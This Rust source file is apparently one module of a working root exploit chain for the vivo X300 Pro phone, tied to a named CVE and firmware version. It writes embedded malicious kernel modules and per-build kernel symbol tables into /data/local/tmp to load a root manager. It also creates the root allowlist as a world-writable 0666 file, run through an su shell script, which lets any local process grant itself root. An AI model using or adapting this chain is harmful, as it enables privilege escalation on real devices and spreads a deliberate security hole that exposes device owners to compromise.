/* vivo X300 Pro (PD2502), CVE-2026-99491 on 17.1.13.12.

   This chain lives in its own module so the v2562 runner keeps compiling
   main.rs statements at the same line numbers: rustc embeds panic locations,
   and runner-build compares the checked-in v2562 runner byte for byte. */

use std::os::unix::fs::PermissionsExt;
use std::path::PathBuf;

use super::{fs, kernel_release, log, proc_gid, proc_uid, su_cmd};

/* The manager LKM and its table are per kernel build; the table names every
 * import the tracer may refuse, so it must come from this build's kallsyms. */
pub fn stage_payload(manager: &str) -> (PathBuf, PathBuf) {
    let release = kernel_release();
    let ota = release.contains("g653286294e02");
    let ko: &[u8] = match manager {
        "finasu" => include_bytes!("../../payload/v2502w_finasu.ko"),
        "yukisu" => include_bytes!("../../payload/yukisu_ksu.ko"),
        _ => include_bytes!("../../payload/v2502w_ksu.ko"),
    };
    /* Every table is per kernel build: a refused name is a text symbol too,
     * and a stale value makes the module call the wrong address.  FinaSU
     * 2.0.x imports the same set the wide table carries, so it uses that
     * table instead of a pinned 1.8.3 list. */
    let syms: &[u8] = match manager {
        "next" if ota => include_bytes!("../../payload/v2502w_syms_g653286294.txt"),
        "next" => include_bytes!("../../payload/v2502w_syms_g7dd0640b.txt"),
        _ if ota => include_bytes!("../../payload/v2502w_syms_all_g653286294.txt"),
        _ => include_bytes!("../../payload/v2502w_syms_all_g7dd0640b.txt"),
    };
    /* A fresh directory per run: /data/local/tmp entries touched by the chain
     * become vendor-protected, and reusing one silently failed a load. */
    let dir = PathBuf::from(format!("/data/local/tmp/v2502w-{}", std::process::id()));
    let ko_path = dir.join("lkm.ko");
    let syms_path = dir.join("syms.txt");
    if fs::create_dir_all(&dir).is_err()
        || fs::write(&ko_path, ko).is_err()
        || fs::write(&syms_path, syms).is_err()
    {
        log("V2502W_PAYLOAD_WRITE_FAIL");
    } else {
        log(&format!(
            "V2502W_PAYLOAD manager={manager} release={release} dir={} ko={} bytes syms={} bytes",
            dir.display(),
            ko.len(),
            syms.len()
        ));
    }
    /* Staging runs before spawn_plant, so the store exists before the module
     * loads. */
    vivo_allowlist_precreate();
    (ko_path, syms_path)
}

/* The module's allowlist path is patched to /data/local/tmp/.ksu.  The stock
 * manager module inherits a cred with fsuid 0 but no CAP_DAC_OVERRIDE, so it
 * cannot create the store; it can only write a file whose mode lets the
 * copied cred through.  Create it as shell (the owner of /data/local/tmp),
 * world-writable, before the module loads. */
fn vivo_allowlist_precreate() {
    const NEW: &str = "/data/local/tmp/.ksu";
    match fs::OpenOptions::new().create(true).write(true).open(NEW) {
        Ok(_) => {
            let _ = fs::set_permissions(NEW, fs::Permissions::from_mode(0o666));
            log("ALLOWLIST_PRESTORE=ready");
        }
        Err(e) => log(&format!("ALLOWLIST_PRESTORE=err:{e}")),
    }
}

/* The module cannot reopen a 0600 store after the copied cred lands, so keep
 * it world-writable. */
pub fn vivo_allowlist_prepare() {
    let (Some(uid), Some(gid)) = (proc_uid(), proc_gid()) else {
        log("ALLOWLIST_ACCESS=no-ids");
        return;
    };
    const NEW: &str = "/data/local/tmp/.ksu";
    const OLD: &str = "/data/adb/ksu/.allowlist";
    /* One-time migration, and only while the new store is still empty: after
     * that the kernel owns the file and a copy would clobber a newer list.
     * The old path becomes a symlink so the manager's allowlist backup (and
     * anything else reading the documented location) still sees the store. */
    let script = format!(
        "if [ ! -s {NEW} ] && [ -s {OLD} ] && [ ! -L {OLD} ]; then cp -p {OLD} {NEW}; fi; \
         [ -e {NEW} ] || : > {NEW}; \
         chown {uid}:{gid} {NEW} && chmod 0666 {NEW}; \
         [ -L {OLD} ] || ln -sfn {NEW} {OLD}; \
         stat -c '%a %u:%g %n' {NEW} {OLD}"
    );
    let (rc, out) = su_cmd(&script);
    log(&format!("ALLOWLIST_ACCESS uid={uid} gid={gid} rc={rc}"));
    for line in out.lines().filter(|l| !l.trim().is_empty()) {
        log(&format!("ALLOWLIST_STAT {line}"));
    }
}
